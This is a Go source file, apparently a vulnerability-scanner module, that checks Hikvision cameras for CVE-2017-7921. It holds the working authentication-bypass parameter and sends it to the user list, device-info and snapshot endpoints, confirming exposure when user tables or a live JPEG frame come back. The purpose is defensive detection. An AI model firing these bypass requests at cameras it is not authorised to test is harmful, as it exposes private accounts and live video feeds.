package modules

import (
	"bytes"
	"strings"
)

const (
	cve20177921ID   = "CVE-2017-7921"
	cve20177921Auth = "auth=YWRtaW46MTEK"
)

type cve20177921 struct{}

func init() { Register(&cve20177921{}) }

func (m *cve20177921) ID() string       { return cve20177921ID }
func (m *cve20177921) Vendor() string   { return "hikvision" }
func (m *cve20177921) Severity() string { return "critical" }
func (m *cve20177921) Description() string {
	return "Hikvision improper authentication — unauthenticated privileged access via crafted auth query parameter"
}

func (m *cve20177921) Detect(ctx *ScanContext) *Match {
	if !ctx.HasBrand("hikvision") {
		return nil
	}
	if ev := m.probeUsers(ctx); ev != "" {
		return &Match{CVE: m.ID(), Severity: m.Severity(), Confidence: "high", Evidence: ev}
	}
	if ev := m.probeDeviceInfo(ctx); ev != "" {
		return &Match{CVE: m.ID(), Severity: m.Severity(), Confidence: "high", Evidence: ev}
	}
	if ev := m.probeSnapshot(ctx); ev != "" {
		return &Match{CVE: m.ID(), Severity: m.Severity(), Confidence: "medium", Evidence: ev}
	}
	return nil
}

func (m *cve20177921) probeUsers(ctx *ScanContext) string {
	resp, body, err := ctx.Get("/Security/users?" + cve20177921Auth)
	if err != nil || resp.StatusCode != 200 {
		return ""
	}
	if !looksLikeHikvisionUserList(body) {
		return ""
	}
	return "/Security/users returned a user table without authentication"
}

func (m *cve20177921) probeDeviceInfo(ctx *ScanContext) string {
	resp, body, err := ctx.Get("/System/deviceInfo?" + cve20177921Auth)
	if err != nil || resp.StatusCode != 200 {
		return ""
	}
	if !looksLikeHikvisionDeviceInfo(body) {
		return ""
	}
	return "/System/deviceInfo returned device metadata without authentication"
}

var jpegMagic = []byte{0xFF, 0xD8, 0xFF}

func (m *cve20177921) probeSnapshot(ctx *ScanContext) string {
	resp, body, err := ctx.Get("/onvif-http/snapshot?" + cve20177921Auth)
	if err != nil || resp.StatusCode != 200 {
		return ""
	}
	if !bytes.HasPrefix(body, jpegMagic) {
		return ""
	}
	return "/onvif-http/snapshot returned a live JPEG frame without authentication"
}

func looksLikeHikvisionUserList(body []byte) bool {
	s := strings.ToLower(string(body))
	hasList := strings.Contains(s, "<userlist") || strings.Contains(s, `"userlist"`)
	if !hasList {
		return false
	}
	return strings.Contains(s, "<username") || strings.Contains(s, `"username"`)
}

func looksLikeHikvisionDeviceInfo(body []byte) bool {
	s := strings.ToLower(string(body))
	signals := 0
	for _, needle := range []string{
		"<devicename", "<deviceinfo", "<firmwareversion",
		"<serialnumber", "<macaddress", "<model",
	} {
		if strings.Contains(s, needle) {
			signals++
		}
	}
	return signals >= 2
}
